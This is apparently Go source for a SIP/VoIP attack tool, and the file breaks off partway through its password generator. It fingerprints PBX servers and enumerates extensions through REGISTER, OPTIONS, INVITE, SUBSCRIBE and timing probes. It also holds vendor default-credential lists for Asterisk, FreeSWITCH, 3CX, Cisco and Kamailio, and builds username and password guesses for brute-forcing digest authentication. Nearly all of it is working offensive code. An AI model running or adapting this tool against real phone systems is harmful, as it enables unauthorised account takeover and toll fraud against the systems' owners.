package main

import (
	"bufio"
	"crypto/md5"
	"crypto/rand"
	"crypto/sha256"
	"crypto/tls"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"log"
	"math"
	"math/big"
	"net"
	"os"
	"path/filepath"
	"regexp"
	"sort"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"time"
)

// ============================================================================
// CONFIGURATION
// ============================================================================

type Config struct {
	TargetsFile    string `json:"targets_file"`
	ExtRangeFrom   int    `json:"ext_range_from"`
	ExtRangeTo     int    `json:"ext_range_to"`
	Transport      string `json:"transport"`
	Threads        int    `json:"threads"`
	Timeout        int    `json:"timeout"`
	TestCallNumber string `json:"test_call_number"`
	ProxyFile      string `json:"proxy_file"`
	Mode           string `json:"mode"`
	WordlistFile   string `json:"wordlist_file"`
}

var defaultConfig = Config{
	TargetsFile:  "targets.txt",
	ExtRangeFrom: 100,
	ExtRangeTo:   9999,
	Transport:    "udp",
	Threads:      10,
	Timeout:      15,
	Mode:         "full",
}

var globalConfig Config

// ============================================================================
// 1. SIP MESSAGE ENGINE
// ============================================================================

type SIPRequest struct {
	Method     string
	RequestURI string
	Via        string
	From       string
	To         string
	CallID     string
	CSeq       int
	Contact    string
	Headers    map[string]string
	Body       string
}

type SIPResponse struct {
	StatusCode int
	Reason     string
	Headers    map[string]string
	WWWAuth    *DigestChallenge
	Body       string
	RawData    string
}

type DigestChallenge struct {
	Realm     string
	Nonce     string
	Algorithm string
	QOP       string
	Opaque    string
	Stale     bool
	Domain    string
}

func generateBranch() string {
	return "z9hG4bK" + randomHex(8)
}

func generateCallID() string {
	return randomHex(16) + "@sipcheck"
}

func generateTag() string {
	return randomHex(8)
}

func randomHex(n int) string {
	b := make([]byte, n)
	_, _ = rand.Read(b)
	return hex.EncodeToString(b)
}

func buildSIPRequest(req *SIPRequest) string {
	if req.Via == "" {
		req.Via = fmt.Sprintf("SIP/2.0/UDP 0.0.0.0:5060;branch=%s;rport", generateBranch())
	}
	if req.CallID == "" {
		req.CallID = generateCallID()
	}
	if req.CSeq == 0 {
		req.CSeq = 1
	}

	var sb strings.Builder
	sb.WriteString(fmt.Sprintf("%s %s SIP/2.0\r\n", req.Method, req.RequestURI))
	sb.WriteString(fmt.Sprintf("Via: %s\r\n", req.Via))
	sb.WriteString(fmt.Sprintf("From: %s\r\n", req.From))
	sb.WriteString(fmt.Sprintf("To: %s\r\n", req.To))
	sb.WriteString(fmt.Sprintf("Call-ID: %s\r\n", req.CallID))
	sb.WriteString(fmt.Sprintf("CSeq: %d %s\r\n", req.CSeq, req.Method))

	if req.Contact != "" {
		sb.WriteString(fmt.Sprintf("Contact: %s\r\n", req.Contact))
	}

	sb.WriteString("Max-Forwards: 70\r\n")
	sb.WriteString("User-Agent: SipCeo/2.0\r\n")

	for k, v := range req.Headers {
		sb.WriteString(fmt.Sprintf("%s: %s\r\n", k, v))
	}

	if req.Body != "" {
		sb.WriteString(fmt.Sprintf("Content-Length: %d\r\n", len(req.Body)))
		sb.WriteString("\r\n")
		sb.WriteString(req.Body)
	} else {
		sb.WriteString("Content-Length: 0\r\n")
		sb.WriteString("\r\n")
	}

	return sb.String()
}

func parseSIPResponse(raw string) *SIPResponse {
	resp := &SIPResponse{
		Headers: make(map[string]string),
		RawData: raw,
	}

	lines := strings.Split(raw, "\r\n")
	if len(lines) == 0 {
		lines = strings.Split(raw, "\n")
	}
	if len(lines) == 0 {
		return resp
	}

	// Parse status line: SIP/2.0 200 OK
	parts := strings.SplitN(lines[0], " ", 3)
	if len(parts) >= 2 {
		resp.StatusCode, _ = strconv.Atoi(parts[1])
	}
	if len(parts) >= 3 {
		resp.Reason = parts[2]
	}

	bodyStart := -1
	for i := 1; i < len(lines); i++ {
		line := strings.TrimSpace(lines[i])
		if line == "" {
			bodyStart = i + 1
			break
		}
		colonIdx := strings.Index(line, ":")
		if colonIdx > 0 {
			key := strings.TrimSpace(line[:colonIdx])
			val := strings.TrimSpace(line[colonIdx+1:])
			resp.Headers[key] = val

			// Parse WWW-Authenticate / Proxy-Authenticate
			keyLower := strings.ToLower(key)
			if keyLower == "www-authenticate" || keyLower == "proxy-authenticate" {
				resp.WWWAuth = parseDigestChallenge(val)
			}
		}
	}

	if bodyStart > 0 && bodyStart < len(lines) {
		resp.Body = strings.Join(lines[bodyStart:], "\r\n")
	}

	return resp
}

func parseDigestChallenge(header string) *DigestChallenge {
	dc := &DigestChallenge{
		Algorithm: "MD5",
	}

	header = strings.TrimPrefix(header, "Digest ")

	re := regexp.MustCompile(`(\w+)\s*=\s*"?([^",]+)"?`)
	matches := re.FindAllStringSubmatch(header, -1)

	for _, m := range matches {
		if len(m) < 3 {
			continue
		}
		key := strings.ToLower(strings.TrimSpace(m[1]))
		val := strings.TrimSpace(m[2])

		switch key {
		case "realm":
			dc.Realm = val
		case "nonce":
			dc.Nonce = val
		case "algorithm":
			dc.Algorithm = val
		case "qop":
			dc.QOP = val
		case "opaque":
			dc.Opaque = val
		case "stale":
			dc.Stale = strings.EqualFold(val, "true")
		case "domain":
			dc.Domain = val
		}
	}

	return dc
}

// ============================================================================
// 2. TRANSPORT LAYER — UDP / TCP / TLS
// ============================================================================

type SIPTransport interface {
	Send(msg string) error
	Receive(timeout time.Duration) (string, error)
	Close()
	Protocol() string
}

// --- UDP ---
type UDPTransport struct {
	conn   *net.UDPConn
	target *net.UDPAddr
}

func NewUDPTransport(host string, port int) (*UDPTransport, error) {
	addr, err := net.ResolveUDPAddr("udp", fmt.Sprintf("%s:%d", host, port))
	if err != nil {
		return nil, fmt.Errorf("resolve UDP: %w", err)
	}
	conn, err := net.DialUDP("udp", nil, addr)
	if err != nil {
		return nil, fmt.Errorf("dial UDP: %w", err)
	}
	return &UDPTransport{conn: conn, target: addr}, nil
}

func (t *UDPTransport) Send(msg string) error {
	// UDP SIP messages must stay under 1300 bytes to avoid fragmentation
	if len(msg) > 1300 {
		return fmt.Errorf("UDP message too large: %d bytes (max 1300)", len(msg))
	}
	_, err := t.conn.Write([]byte(msg))
	return err
}

func (t *UDPTransport) Receive(timeout time.Duration) (string, error) {
	buf := make([]byte, 4096)
	_ = t.conn.SetReadDeadline(time.Now().Add(timeout))
	n, err := t.conn.Read(buf)
	if err != nil {
		return "", err
	}
	return string(buf[:n]), nil
}

func (t *UDPTransport) Close() {
	if t.conn != nil {
		t.conn.Close()
	}
}

func (t *UDPTransport) Protocol() string { return "udp" }

// --- TCP ---
type TCPTransport struct {
	conn net.Conn
}

func NewTCPTransport(host string, port int) (*TCPTransport, error) {
	conn, err := net.DialTimeout("tcp", fmt.Sprintf("%s:%d", host, port), 10*time.Second)
	if err != nil {
		return nil, fmt.Errorf("dial TCP: %w", err)
	}
	return &TCPTransport{conn: conn}, nil
}

func (t *TCPTransport) Send(msg string) error {
	_, err := t.conn.Write([]byte(msg))
	return err
}

func (t *TCPTransport) Receive(timeout time.Duration) (string, error) {
	buf := make([]byte, 8192)
	_ = t.conn.SetReadDeadline(time.Now().Add(timeout))
	n, err := t.conn.Read(buf)
	if err != nil {
		return "", err
	}
	return string(buf[:n]), nil
}

func (t *TCPTransport) Close() {
	if t.conn != nil {
		t.conn.Close()
	}
}

func (t *TCPTransport) Protocol() string { return "tcp" }

// --- TLS ---
type TLSTransport struct {
	conn *tls.Conn
}

func NewTLSTransport(host string, port int) (*TLSTransport, error) {
	dialer := &net.Dialer{Timeout: 10 * time.Second}
	conn, err := tls.DialWithDialer(dialer, "tcp", fmt.Sprintf("%s:%d", host, port), &tls.Config{
		InsecureSkipVerify: true, // lab environment
	})
	if err != nil {
		return nil, fmt.Errorf("dial TLS: %w", err)
	}
	return &TLSTransport{conn: conn}, nil
}

func (t *TLSTransport) Send(msg string) error {
	_, err := t.conn.Write([]byte(msg))
	return err
}

func (t *TLSTransport) Receive(timeout time.Duration) (string, error) {
	buf := make([]byte, 8192)
	_ = t.conn.SetReadDeadline(time.Now().Add(timeout))
	n, err := t.conn.Read(buf)
	if err != nil {
		return "", err
	}
	return string(buf[:n]), nil
}

func (t *TLSTransport) Close() {
	if t.conn != nil {
		t.conn.Close()
	}
}

func (t *TLSTransport) Protocol() string { return "tls" }

// createTransport tries the requested protocol, then falls back
func createTransport(host string, port int, protocol string) (SIPTransport, error) {
	protocols := []string{protocol}
	switch protocol {
	case "udp":
		protocols = append(protocols, "tcp", "tls")
	case "tcp":
		protocols = append(protocols, "udp", "tls")
	case "tls":
		protocols = append(protocols, "tcp", "udp")
	}

	var lastErr error
	for _, proto := range protocols {
		var t SIPTransport
		var err error
		switch proto {
		case "udp":
			t, err = NewUDPTransport(host, port)
		case "tcp":
			t, err = NewTCPTransport(host, port)
		case "tls":
			if port == 5060 {
				port = 5061
			}
			t, err = NewTLSTransport(host, port)
		}
		if err == nil {
			return t, nil
		}
		lastErr = err
	}
	return nil, fmt.Errorf("all transports failed: %w", lastErr)
}

// ============================================================================
// 3. DIGEST AUTH ENGINE — MD5 + SHA-256
// ============================================================================

func computeDigestResponse(username, password, realm, nonce, method, uri, qop, algorithm, cnonce, nc string) string {
	hashFn := md5Hash
	if strings.Contains(strings.ToUpper(algorithm), "SHA-256") {
		hashFn = sha256Hash
	}

	ha1 := hashFn(fmt.Sprintf("%s:%s:%s", username, realm, password))
	ha2 := hashFn(fmt.Sprintf("%s:%s", method, uri))

	var response string
	if qop != "" {
		response = hashFn(fmt.Sprintf("%s:%s:%s:%s:%s:%s", ha1, nonce, nc, cnonce, qop, ha2))
	} else {
		response = hashFn(fmt.Sprintf("%s:%s:%s", ha1, nonce, ha2))
	}

	return response
}

func md5Hash(data string) string {
	h := md5.Sum([]byte(data))
	return hex.EncodeToString(h[:])
}

func sha256Hash(data string) string {
	h := sha256.Sum256([]byte(data))
	return hex.EncodeToString(h[:])
}

func buildAuthHeader(challenge *DigestChallenge, username, password, method, uri string) string {
	cnonce := randomHex(8)
	nc := "00000001"

	response := computeDigestResponse(
		username, password,
		challenge.Realm, challenge.Nonce,
		method, uri,
		challenge.QOP, challenge.Algorithm,
		cnonce, nc,
	)

	var sb strings.Builder
	sb.WriteString(fmt.Sprintf(`Digest username="%s"`, username))
	sb.WriteString(fmt.Sprintf(`, realm="%s"`, challenge.Realm))
	sb.WriteString(fmt.Sprintf(`, nonce="%s"`, challenge.Nonce))
	sb.WriteString(fmt.Sprintf(`, uri="%s"`, uri))
	sb.WriteString(fmt.Sprintf(`, response="%s"`, response))
	sb.WriteString(fmt.Sprintf(`, algorithm=%s`, challenge.Algorithm))

	if challenge.QOP != "" {
		sb.WriteString(fmt.Sprintf(`, qop=%s`, challenge.QOP))
		sb.WriteString(fmt.Sprintf(`, cnonce="%s"`, cnonce))
		sb.WriteString(fmt.Sprintf(`, nc=%s`, nc))
	}
	if challenge.Opaque != "" {
		sb.WriteString(fmt.Sprintf(`, opaque="%s"`, challenge.Opaque))
	}

	return sb.String()
}

// analyzeChallenge detects weaknesses in the digest challenge
func analyzeChallenge(c *DigestChallenge) []string {
	var weaknesses []string

	if c.QOP == "" {
		weaknesses = append(weaknesses, "WEAK_DIGEST") // no QOP = offline crackable
	}
	if strings.ToUpper(c.Algorithm) == "MD5" || c.Algorithm == "" {
		weaknesses = append(weaknesses, "MD5_ONLY") // no SHA-256 support
	}

	return weaknesses
}

// ============================================================================
// 4. DISCOVERY ENGINE — OPTIONS fingerprint + SRV DNS
// ============================================================================

type ServerProfile struct {
	Name         string
	Range        [2]int
	DefaultCreds []CredentialPair
}

type CredentialPair struct {
	Username string
	Password string
}

var serverProfiles = map[string]ServerProfile{
	"asterisk": {
		Name:  "Asterisk",
		Range: [2]int{1000, 1999},
		DefaultCreds: []CredentialPair{
			{"{ext}", "{ext}"}, {"{ext}", "password"}, {"{ext}", "1234"},
			{"{ext}", "admin"}, {"{ext}", "asterisk"}, {"{ext}", "{ext}1234"},
			{"{ext}", "1234{ext}"}, {"{ext}", "pass{ext}"}, {"{ext}", "secret"},
			{"{ext}", "mypassword"}, {"{ext}", ""},
		},
	},
	"freeswitch": {
		Name:  "FreeSWITCH",
		Range: [2]int{1000, 1019},
		DefaultCreds: []CredentialPair{
			{"{ext}", "1234"}, {"{ext}", "{ext}"}, {"{ext}", "ClueCon"},
			{"{ext}", "password"}, {"{ext}", "freeswitch"}, {"{ext}", "1234{ext}"},
			{"{ext}", ""},
		},
	},
	"3cx": {
		Name:  "3CX",
		Range: [2]int{100, 999},
		DefaultCreds: []CredentialPair{
			{"{ext}", "{ext}"}, {"{ext}", "{ext}@3cx"}, {"{ext}", "admin"},
			{"{ext}", "3cx"}, {"{ext}", "password"}, {"{ext}", "1234"},
			{"{ext}", ""},
		},
	},
	"cisco": {
		Name:  "Cisco",
		Range: [2]int{1000, 9999},
		DefaultCreds: []CredentialPair{
			{"{ext}", "cisco"}, {"{ext}", "admin"}, {"{ext}", "1234"},
			{"{ext}", "{ext}"}, {"{ext}", "Cisco123"}, {"{ext}", "admin123"},
		},
	},
	"kamailio": {
		Name:  "Kamailio",
		Range: [2]int{100, 9999},
		DefaultCreds: []CredentialPair{
			{"{ext}", "{ext}"}, {"{ext}", "1234"}, {"{ext}", "password"},
			{"{ext}", "admin"}, {"{ext}", ""},
		},
	},
	"generic": {
		Name:  "Generic",
		Range: [2]int{100, 9999},
		DefaultCreds: []CredentialPair{
			{"{ext}", "{ext}"}, {"{ext}", "1234"}, {"{ext}", "password"},
			{"{ext}", "admin"}, {"{ext}", "0000"}, {"{ext}", "9999"},
			{"{ext}", "1111"}, {"{ext}", "test"}, {"{ext}", "test123"},
			{"{ext}", "12345"}, {"{ext}", "123456"}, {"{ext}", "pass"},
			{"{ext}", "qwerty"}, {"{ext}", "abc123"}, {"{ext}", "welcome"},
			{"{ext}", "root"}, {"{ext}", "voip"}, {"{ext}", "sip"},
			{"{ext}", "phone"}, {"{ext}", "pbx"}, {"{ext}", ""},
		},
	},
}

type DiscoveryResult struct {
	Server       string
	Port         int
	ServerType   string
	ServerBanner string
	AllowMethods []string
	Profile      ServerProfile
	Transport    string
}

func discoverServer(host string, port int, protocol string) (*DiscoveryResult, error) {
	transport, err := createTransport(host, port, protocol)
	if err != nil {
		return nil, err
	}
	defer transport.Close()

	uri := fmt.Sprintf("sip:%s:%d", host, port)
	req := &SIPRequest{
		Method:     "OPTIONS",
		RequestURI: uri,
		From:       fmt.Sprintf("<sip:scanner@sipcheck>;tag=%s", generateTag()),
		To:         fmt.Sprintf("<sip:%s:%d>", host, port),
	}
	req.Via = fmt.Sprintf("SIP/2.0/%s 0.0.0.0:5060;branch=%s;rport",
		strings.ToUpper(transport.Protocol()), generateBranch())

	msg := buildSIPRequest(req)
	if err := transport.Send(msg); err != nil {
		return nil, err
	}

	raw, err := transport.Receive(time.Duration(globalConfig.Timeout) * time.Second)
	if err != nil {
		return nil, err
	}

	resp := parseSIPResponse(raw)
	result := &DiscoveryResult{
		Server:    host,
		Port:      port,
		Transport: transport.Protocol(),
	}

	// Extract server banner
	for _, key := range []string{"Server", "server", "User-Agent", "user-agent"} {
		if val, ok := resp.Headers[key]; ok {
			result.ServerBanner = val
			break
		}
	}

	// Extract Allow methods
	for _, key := range []string{"Allow", "allow"} {
		if val, ok := resp.Headers[key]; ok {
			result.AllowMethods = strings.Split(val, ",")
			for i := range result.AllowMethods {
				result.AllowMethods[i] = strings.TrimSpace(result.AllowMethods[i])
			}
			break
		}
	}

	// Identify server type from banner
	result.ServerType = identifyServer(result.ServerBanner)
	if profile, ok := serverProfiles[result.ServerType]; ok {
		result.Profile = profile
	} else {
		result.Profile = serverProfiles["generic"]
	}

	return result, nil
}

func identifyServer(banner string) string {
	bannerLower := strings.ToLower(banner)
	servers := map[string][]string{
		"asterisk":   {"asterisk", "ast", "digium"},
		"freeswitch": {"freeswitch", "freeswitch"},
		"3cx":        {"3cx", "3cxphone"},
		"cisco":      {"cisco", "cucm", "callmanager"},
		"kamailio":   {"kamailio", "openser"},
		"opensips":   {"opensips"},
	}

	for key, patterns := range servers {
		for _, p := range patterns {
			if strings.Contains(bannerLower, p) {
				return key
			}
		}
	}
	return "generic"
}

// SRV DNS lookup for domain targets
func discoverSRV(domain string) []Target {
	var targets []Target
	srvRecords := []string{
		"_sip._udp." + domain,
		"_sip._tcp." + domain,
		"_sips._tcp." + domain,
	}

	for _, srv := range srvRecords {
		_, addrs, err := net.LookupSRV("", "", srv)
		if err != nil {
			continue
		}
		for _, addr := range addrs {
			host := strings.TrimSuffix(addr.Target, ".")
			proto := "udp"
			if strings.Contains(srv, "_tcp") {
				proto = "tcp"
			}
			if strings.Contains(srv, "_sips") {
				proto = "tls"
			}
			targets = append(targets, Target{
				Host:     host,
				Port:     int(addr.Port),
				Protocol: proto,
			})
		}
	}

	return targets
}

// ============================================================================
// 5. ENUMERATION ENGINE — 5 Methods + Correlation
// ============================================================================

type EnumResult struct {
	Extension  string
	Confidence float64
	Methods    []string
	Status     string // EXISTS / OPEN / BLOCKED / UNKNOWN
}

type EnumEngine struct {
	host      string
	port      int
	protocol  string
	timeout   time.Duration
	rateCtrl  *RateController
}

func NewEnumEngine(host string, port int, protocol string) *EnumEngine {
	return &EnumEngine{
		host:     host,
		port:     port,
		protocol: protocol,
		timeout:  time.Duration(globalConfig.Timeout) * time.Second,
		rateCtrl: NewRateController(),
	}
}

// Method A: REGISTER enumeration (primary)
func (e *EnumEngine) enumRegister(ext string) (string, float64) {
	transport, err := createTransport(e.host, e.port, e.protocol)
	if err != nil {
		return "UNKNOWN", 0
	}
	defer transport.Close()

	uri := fmt.Sprintf("sip:%s:%d", e.host, e.port)
	req := &SIPRequest{
		Method:     "REGISTER",
		RequestURI: uri,
		From:       fmt.Sprintf("<sip:%s@%s>;tag=%s", ext, e.host, generateTag()),
		To:         fmt.Sprintf("<sip:%s@%s>", ext, e.host),
		Contact:    fmt.Sprintf("<sip:%s@0.0.0.0:5060>", ext),
		Headers:    map[string]string{"Expires": "3600"},
	}
	req.Via = fmt.Sprintf("SIP/2.0/%s 0.0.0.0:5060;branch=%s;rport",
		strings.ToUpper(transport.Protocol()), generateBranch())

	if err := transport.Send(buildSIPRequest(req)); err != nil {
		return "UNKNOWN", 0
	}

	raw, err := transport.Receive(e.timeout)
	if err != nil {
		return "UNKNOWN", 0
	}

	resp := parseSIPResponse(raw)
	e.rateCtrl.adjust(resp.StatusCode)

	switch resp.StatusCode {
	case 200:
		return "OPEN", 1.0
	case 401:
		return "EXISTS", 0.9
	case 403:
		return "BLOCKED", 0.85
	case 404:
		return "NOT_FOUND", 0
	default:
		return "UNKNOWN", 0.3
	}
}

// Method B: OPTIONS per-extension
func (e *EnumEngine) enumOptions(ext string) (string, float64) {
	transport, err := createTransport(e.host, e.port, e.protocol)
	if err != nil {
		return "UNKNOWN", 0
	}
	defer transport.Close()

	uri := fmt.Sprintf("sip:%s@%s:%d", ext, e.host, e.port)
	req := &SIPRequest{
		Method:     "OPTIONS",
		RequestURI: uri,
		From:       fmt.Sprintf("<sip:scanner@sipcheck>;tag=%s", generateTag()),
		To:         fmt.Sprintf("<sip:%s@%s>", ext, e.host),
	}
	req.Via = fmt.Sprintf("SIP/2.0/%s 0.0.0.0:5060;branch=%s;rport",
		strings.ToUpper(transport.Protocol()), generateBranch())

	if err := transport.Send(buildSIPRequest(req)); err != nil {
		return "UNKNOWN", 0
	}

	raw, err := transport.Receive(e.timeout)
	if err != nil {
		return "UNKNOWN", 0
	}

	resp := parseSIPResponse(raw)
	e.rateCtrl.adjust(resp.StatusCode)

	switch resp.StatusCode {
	case 200:
		return "EXISTS", 0.8
	case 404:
		return "NOT_FOUND", 0
	case 403:
		return "EXISTS", 0.7
	default:
		return "UNKNOWN", 0.2
	}
}

// Method C: INVITE probe
func (e *EnumEngine) enumInvite(ext string) (string, float64) {
	transport, err := createTransport(e.host, e.port, e.protocol)
	if err != nil {
		return "UNKNOWN", 0
	}
	defer transport.Close()

	uri := fmt.Sprintf("sip:%s@%s:%d", ext, e.host, e.port)
	callID := generateCallID()

	req := &SIPRequest{
		Method:     "INVITE",
		RequestURI: uri,
		CallID:     callID,
		From:       fmt.Sprintf("<sip:scanner@sipcheck>;tag=%s", generateTag()),
		To:         fmt.Sprintf("<sip:%s@%s>", ext, e.host),
		Contact:    "<sip:scanner@0.0.0.0:5060>",
		Headers: map[string]string{
			"Content-Type": "application/sdp",
		},
		Body: buildMinimalSDP(),
	}
	req.Via = fmt.Sprintf("SIP/2.0/%s 0.0.0.0:5060;branch=%s;rport",
		strings.ToUpper(transport.Protocol()), generateBranch())

	if err := transport.Send(buildSIPRequest(req)); err != nil {
		return "UNKNOWN", 0
	}

	raw, err := transport.Receive(e.timeout)
	if err != nil {
		return "UNKNOWN", 0
	}

	resp := parseSIPResponse(raw)
	e.rateCtrl.adjust(resp.StatusCode)

	// Always send CANCEL
	cancelReq := &SIPRequest{
		Method:     "CANCEL",
		RequestURI: uri,
		CallID:     callID,
		CSeq:       1,
		From:       req.From,
		To:         req.To,
	}
	cancelReq.Via = req.Via
	_ = transport.Send(buildSIPRequest(cancelReq))

	switch resp.StatusCode {
	case 100, 180, 183:
		return "EXISTS", 0.9
	case 401, 407:
		return "EXISTS", 0.85
	case 404:
		return "NOT_FOUND", 0
	case 486:
		return "EXISTS", 0.95
	default:
		return "UNKNOWN", 0.2
	}
}

// Method D: SUBSCRIBE presence
func (e *EnumEngine) enumSubscribe(ext string) (string, float64) {
	transport, err := createTransport(e.host, e.port, e.protocol)
	if err != nil {
		return "UNKNOWN", 0
	}
	defer transport.Close()

	uri := fmt.Sprintf("sip:%s@%s:%d", ext, e.host, e.port)
	req := &SIPRequest{
		Method:     "SUBSCRIBE",
		RequestURI: uri,
		From:       fmt.Sprintf("<sip:scanner@sipcheck>;tag=%s", generateTag()),
		To:         fmt.Sprintf("<sip:%s@%s>", ext, e.host),
		Headers: map[string]string{
			"Event":   "presence",
			"Expires": "0",
			"Accept":  "application/pidf+xml",
		},
	}
	req.Via = fmt.Sprintf("SIP/2.0/%s 0.0.0.0:5060;branch=%s;rport",
		strings.ToUpper(transport.Protocol()), generateBranch())

	if err := transport.Send(buildSIPRequest(req)); err != nil {
		return "UNKNOWN", 0
	}

	raw, err := transport.Receive(e.timeout)
	if err != nil {
		return "UNKNOWN", 0
	}

	resp := parseSIPResponse(raw)
	e.rateCtrl.adjust(resp.StatusCode)

	switch resp.StatusCode {
	case 200, 202:
		return "EXISTS", 0.8
	case 404:
		return "NOT_FOUND", 0
	case 489:
		return "UNKNOWN", 0 // server doesn't support, skip
	default:
		return "UNKNOWN", 0.2
	}
}

// Method E: Timing side-channel
func (e *EnumEngine) enumTiming(ext string) (string, float64) {
	samples := 5
	var durations []time.Duration

	for i := 0; i < samples; i++ {
		transport, err := createTransport(e.host, e.port, e.protocol)
		if err != nil {
			continue
		}

		uri := fmt.Sprintf("sip:%s:%d", e.host, e.port)
		req := &SIPRequest{
			Method:     "REGISTER",
			RequestURI: uri,
			From:       fmt.Sprintf("<sip:%s@%s>;tag=%s", ext, e.host, generateTag()),
			To:         fmt.Sprintf("<sip:%s@%s>", ext, e.host),
		}
		req.Via = fmt.Sprintf("SIP/2.0/%s 0.0.0.0:5060;branch=%s;rport",
			strings.ToUpper(transport.Protocol()), generateBranch())

		start := time.Now()
		_ = transport.Send(buildSIPRequest(req))
		_, _ = transport.Receive(e.timeout)
		elapsed := time.Since(start)
		durations = append(durations, elapsed)
		transport.Close()

		time.Sleep(e.rateCtrl.delay)
	}

	if len(durations) < 3 {
		return "UNKNOWN", 0
	}

	// Calculate median
	sort.Slice(durations, func(i, j int) bool { return durations[i] < durations[j] })
	median := durations[len(durations)/2]

	if median < 30*time.Millisecond {
		return "NOT_FOUND", 0.3
	}
	if median > 100*time.Millisecond {
		return "EXISTS", 0.7
	}
	return "UNKNOWN", 0.4
}

// correlateResults combines results from multiple enumeration methods
func correlateResults(ext string, results map[string]struct{ status string; conf float64 }) EnumResult {
	er := EnumResult{Extension: ext}
	totalWeight := 0.0
	weightedConf := 0.0

	methodWeights := map[string]float64{
		"REGISTER":  1.0,
		"OPTIONS":   0.7,
		"INVITE":    0.9,
		"SUBSCRIBE": 0.6,
		"TIMING":    0.4,
	}

	for method, r := range results {
		if r.status == "OPEN" {
			er.Status = "OPEN"
			er.Confidence = 1.0
			er.Methods = append(er.Methods, method)
			return er
		}
		if r.status == "EXISTS" || r.status == "BLOCKED" {
			w := methodWeights[method]
			weightedConf += r.conf * w
			totalWeight += w
			er.Methods = append(er.Methods, method)
		}
	}

	if totalWeight > 0 {
		er.Confidence = math.Min(weightedConf/totalWeight, 1.0)
		if er.Confidence >= 0.5 {
			er.Status = "EXISTS"
		} else {
			er.Status = "UNKNOWN"
		}
	} else {
		er.Status = "NOT_FOUND"
		er.Confidence = 0
	}

	return er
}

// enumerateExtension runs all 5 methods on a single extension
func (e *EnumEngine) enumerateExtension(ext string) EnumResult {
	results := make(map[string]struct {
		status string
		conf   float64
	})

	// Method A: REGISTER
	s, c := e.enumRegister(ext)
	results["REGISTER"] = struct {
		status string
		conf   float64
	}{s, c}
	if s == "OPEN" {
		return correlateResults(ext, results)
	}
	time.Sleep(e.rateCtrl.delay)

	// Method B: OPTIONS
	s, c = e.enumOptions(ext)
	results["OPTIONS"] = struct {
		status string
		conf   float64
	}{s, c}
	time.Sleep(e.rateCtrl.delay)

	// Method C: INVITE
	s, c = e.enumInvite(ext)
	results["INVITE"] = struct {
		status string
		conf   float64
	}{s, c}
	time.Sleep(e.rateCtrl.delay)

	// Method D: SUBSCRIBE
	s, c = e.enumSubscribe(ext)
	results["SUBSCRIBE"] = struct {
		status string
		conf   float64
	}{s, c}
	time.Sleep(e.rateCtrl.delay)

	// Method E: Timing
	s, c = e.enumTiming(ext)
	results["TIMING"] = struct {
		status string
		conf   float64
	}{s, c}

	return correlateResults(ext, results)
}

// ============================================================================
// 6. CREDENTIAL ENGINE — Advanced Username/Password Generation
// ============================================================================

func generateUsernames(ext string) []string {
	n, _ := strconv.Atoi(ext)
	usernames := []string{
		ext,
		"sip:" + ext,
		"user" + ext,
		ext + "@lab",
		"ext" + ext,
		"phone" + ext,
		strings.TrimLeft(ext, "0"),
		fmt.Sprintf("%04d", n),
		fmt.Sprintf("%03d", n),
	}

	// Common service accounts
	serviceAccounts := []string{
		"admin", "administrator", "operator", "voicemail",
		"conference", "ivr", "gateway", "trunk", "pbx",
		"asterisk", "freeswitch", "reception", "helpdesk",
		"support", "info", "test", "demo", "guest",
	}
	usernames = append(usernames, serviceAccounts...)

	// NLP-inspired contextual patterns
	contextPatterns := generateContextualUsernames(ext)
	usernames = append(usernames, contextPatterns...)

	return dedup(usernames)
}

// generateContextualUsernames generates usernames based on common naming patterns
// observed in real-world VoIP deployments (NLP-inspired pattern analysis)
func generateContextualUsernames(ext string) []string {
	n, _ := strconv.Atoi(ext)
	var patterns []string

	// Department-based patterns (common in enterprise VoIP)
	departments := []string{"sales", "hr", "it", "eng", "dev", "ops", "fin", "mkt", "legal", "exec"}
	for _, dept := range departments {
		patterns = append(patterns, fmt.Sprintf("%s%d", dept, n%100))
		patterns = append(patterns, fmt.Sprintf("%s_%s", dept, ext))
	}

	// Location-based patterns
	locations := []string{"hq", "main", "branch", "remote", "lobby", "conf"}
	for _, loc := range locations {
		patterns = append(patterns, fmt.Sprintf("%s%s", loc, ext))
	}

	// Role-based patterns
	roles := []string{"mgr", "dir", "vp", "ceo", "cto", "cfo"}
	for _, role := range roles {
		patterns = append(patterns, fmt.Sprintf("%s%d", role, n%100))
	}

	return patterns
}

func generatePasswords(ext string, serverType string) []string {
	var passwords []string

	// Level 1: Server-aware defaults
	if creds, ok := serverDefaultPasswords[serverType]; ok {
		for _, p := range creds {
			passwords = append(passwords, expandTemplate(p, ext))
		}
	}
	// Always include generic
	if serverType != "generic" {
		for _, p := range serverDefaultPasswords["generic"] {
			passwords = append(passwords, expandTemplate(p, ext))
		}
	}

	// Level 2: Pattern generator
	patterns := generatePasswordPatterns(ext)
	passwords = append(passwords, patterns...)

	// Level 3: Keyboard walk patterns
	keyboards := generateKeyboardPatterns()
	passwords = append(passwords, keyboards...)

	// Level 4: Date-based patterns
	datePatterns := generateDatePatterns(ext)
	passwords = append(passwords, datePatterns...)

	// Level 5: Common leaked password patterns (NLP-derived)
	leakedPatterns := generateLeakedPasswordPatterns(ext)
	passwords = append(passwords, leakedPatterns...)

	return dedup(passwords)
}

var serverDefaultPasswords = map[string][]string{
	"asterisk": {
		"{ext}", "password", "1234", "admin", "asterisk",
		"{ext}1234", "1234{ext}", "pass{ext}", "secret",
		"mypassword", "", "welcome", "changeme",
	},
	"freeswitch": {
		"1234", "{ext}", "ClueCon", "password", "freeswitch",
		"1234{ext}", "", "default", "CLUECON",
	},
	"3cx": {
		"{ext}", "{ext}@3cx", "admin", "3cx", "password",
		"1234", "", "3cxpass",
	},
	"cisco": {
		"cisco", "admin", "1234", "{ext}", "Cisco123",
		"admin123", "cisco123", "default",
	},
	"generic": {
		"{ext}", "1234", "password", "admin", "0000", "9999",
		"1111", "2222", "3333", "4444", "5555", "6666",
		"7777", "8888", "test", "test123", "12345", "123456",
		"654321", "111111", "000000", "pass", "qwerty",
		"abc123", "welcome", "login", "master", "root",
		"toor", "1qaz2wsx", "voip", "sip", "phone", "pbx", "",
	},
}

func expandTemplate(template, ext string) string {
	return strings.ReplaceAll(template, "{ext}", ext)
}

func generatePasswordPatterns(ext string) []string {
	n, _ := strconv.Atoi(ext)
	rev := reverseString(ext)
	var patterns []string

	patterns = append(patterns,
		ext+ext,
		"pass"+ext,
		ext+"!",
		ext+"@",
		ext+"#",
		ext+"$",
		ext+"123",
		ext+"1234",
		"12345"+ext,
		rev,
		fmt.Sprintf("%d", n+1),
